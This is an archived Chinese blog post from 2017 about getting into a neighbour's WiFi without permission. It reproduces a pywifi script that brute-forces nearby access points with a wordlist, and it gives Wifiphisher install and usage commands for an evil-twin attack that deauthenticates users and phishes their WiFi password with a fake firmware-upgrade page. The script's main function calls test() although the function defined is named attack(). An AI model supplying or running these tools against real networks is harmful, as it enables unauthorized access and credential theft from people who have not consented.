---
title: 蹭隔壁的WiFI // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/wifi-attack.html
published_at: '2017-02-12'
archived_at: '2026-12-29'
category: 14-hardware-iot-ics
tags: []
summary: Know it then hack it!
license: 版权归原作者所有
content_hash: sha256:790921bc212e0fbd887b38d2d4eabfca01900e2bd3e88d4a55a88d1d13f37cff
---

> **原文标题**：蹭隔壁的WiFI // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/wifi-attack.html>
> **发布日期**：2017-02-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20170213

前言

最近在家，由于某些原因家里还没网。老是去别人家蹭，都不好意思了。也试着跑隔壁的弱口令，但是没解决，想跑Pin吧，但是没环境。几经挫折，最后终于拿下了，可是信号好差……

# 概述

其实，我们蹭到隔壁无线的方法，最笨的有咱们可以跑跑字典阿，试试弱口令阿，实在不行，咱们可以利用Kali下的工具跑跑Pin码，甚至做一些更猥琐的事情。比如下面的内容。

# 0x01 跑字典

一开始我试了几个弱口令，但是虽然是小村子，但是隔壁的wifi还是不少，我总不能一个一个试吧，这一点都不优雅，所以想到之前看到的python的一个模块，叫**pywifi**。得 咱们写一个脚本来跑跑密码吧。

关键代码如下
**热点扫描**

```python
def scans(face,timeout):
    #开始扫描
    face.scan()
    time.sleep(timeout)
    #在若干秒后获取扫描结果
    return face.scan_results()
```

**热点攻击**

```python
def attack(i,face,x,key,stu,ts):
    #显示对应网络名称，考虑到部分中文名啧显示bssid
    showID = x.bssid if len(x.ssid)>len(x.bssid) else x.ssid
    #迭代字典并进行爆破
    for n,k in enumerate(key):
        x.key = k.strip()
        #移除所有热点配置
        face.remove_all_network_profiles()
        #讲封装好的目标尝试连接
        face.connect(face.add_network_profile(x))
        #初始化状态码，考虑到用0会发生些逻辑错误
        code = 10
        t1 = time.time()
        #循环刷新状态，如果置为0则密码错误，如超时则进行下一个
        while code!=0 :
            time.sleep(0.1)
            code = face.status()
            now = time.time()-t1
            if now>ts:
                break
            stu.write("\r%-*s| %-*s| %s |%*.2fs| %-*s |  %-*s %*s"%(6,i,18,showID,code,5,now,7,x.signal,10,len(key)-n,10,k.replace("\n","")))
            stu.flush()
            if code == 4:
                face.disconnect()
                return "%-*s| %s | %*s |%*s\n"%(20,x.ssid,x.bssid,3,x.signal,15,k)
    return False
```

```python
def main():
    #扫描时常
    scantimes = 3
    #单个密码测试延迟
    testtimes = 15
    output = sys.stdout
    #结果文件保存路径
    files = "TestRes.txt"
    #字典列表
    keys = open(sys.argv[1],"r").readlines()
    print "|KEYS %s"%(len(keys))
    #实例化一个pywifi对象
    wifi = PyWiFi()
    #选择定一个网卡并赋值于iface
    iface = wifi.interfaces()[0]
    #通过iface进行一个时常为scantimes的扫描并获取附近的热点基础配置
    scanres = scans(iface,scantimes)
    #统计附近被发现的热点数量
    nums = len(scanres)
    print "|SCAN GET %s"%(nums)
    print "%s\n%-*s| %-*s| %-*s| %-*s | %-*s | %-*s %*s \n%s"%("-"*70,6,"WIFIID",18,"SSID OR BSSID",2,"N",4,"time",7,"signal",10,"KEYNUM",10,"KEY","="*70)
    #将每一个热点信息逐一进行测试
    for i,x in enumerate(scanres):
        #测试完毕后，成功的结果讲存储到files中
        res = test(nums-i,iface,x,keys,output,testtimes)
        if res:
            open(files,"a").write(res)
```

*作者：面包君
链接：<https://zhuanlan.zhihu.com/p/25149544>*

但是一点软用都没有，没辙，难道我也要去跑Pin码吗？但是峰回路转，我看到这篇文章附赠了一个链接。

# 0x02 wifiphisher

**主要原理**

- 创建一个伪AP来“狸猫换太子”，然后撤销用户AP的授权，
- 通知用户需要进行“固件升级”，需要重新验证密码。你的假AP由于具有相同的SSID，用户便会“交代”密码。
- 这样你就能得到用户的密码，并且让用户采用你的伪AP做为自己的接入点。而对方一无所知。

从文章的介绍来看，是有相似的脚本的，比如它所提到的`Airsnaf`，不过这里文章所说的是Wifiphisher
Github源码 [链接](https://github.com/sophron/wifiphisher/releases/)
**安装**

```bash
git clone https://github.com/sophron/wifiphisher.git # Download the latest revision
cd wifiphisher # Switch to tool's directory
sudo python setup.py install # Install any dependencies (Currently, hostapd, dnsmasq, PyRIC, blessings)
```

**Usage**

```bash
wifiphisher -aI wlan0 -jI wlan4 -p firmware-upgrade
```

```bash
wifiphisher --essid CONFERENCE_WIFI -p plugin_update -pK s3cr3tp4ssw0rd
```

[![](https://camo.githubusercontent.com/a5c1a17024a880122d4fa0c825f60112eda5d79f/68747470733a2f2f736f7068726f6e2e6769746875622e696f2f77696669706869736865722f7373352e706e67)](https://camo.githubusercontent.com/a5c1a17024a880122d4fa0c825f60112eda5d79f/68747470733a2f2f736f7068726f6e2e6769746875622e696f2f77696669706869736865722f7373352e706e67)
[![](https://camo.githubusercontent.com/edac2b531e778d7c1e899743e5aecda7e322e1b5/68747470733a2f2f736f7068726f6e2e6769746875622e696f2f77696669706869736865722f7373322e706e67)](https://camo.githubusercontent.com/edac2b531e778d7c1e899743e5aecda7e322e1b5/68747470733a2f2f736f7068726f6e2e6769746875622e696f2f77696669706869736865722f7373322e706e67)

更多详细资料 [项目地址](https://github.com/sophron/wifiphisher)
[文章地址](http://www.leiphone.com/news/201510/bKHbxozIz7zyYCFy.html)

EOFCHECKSUM_OK
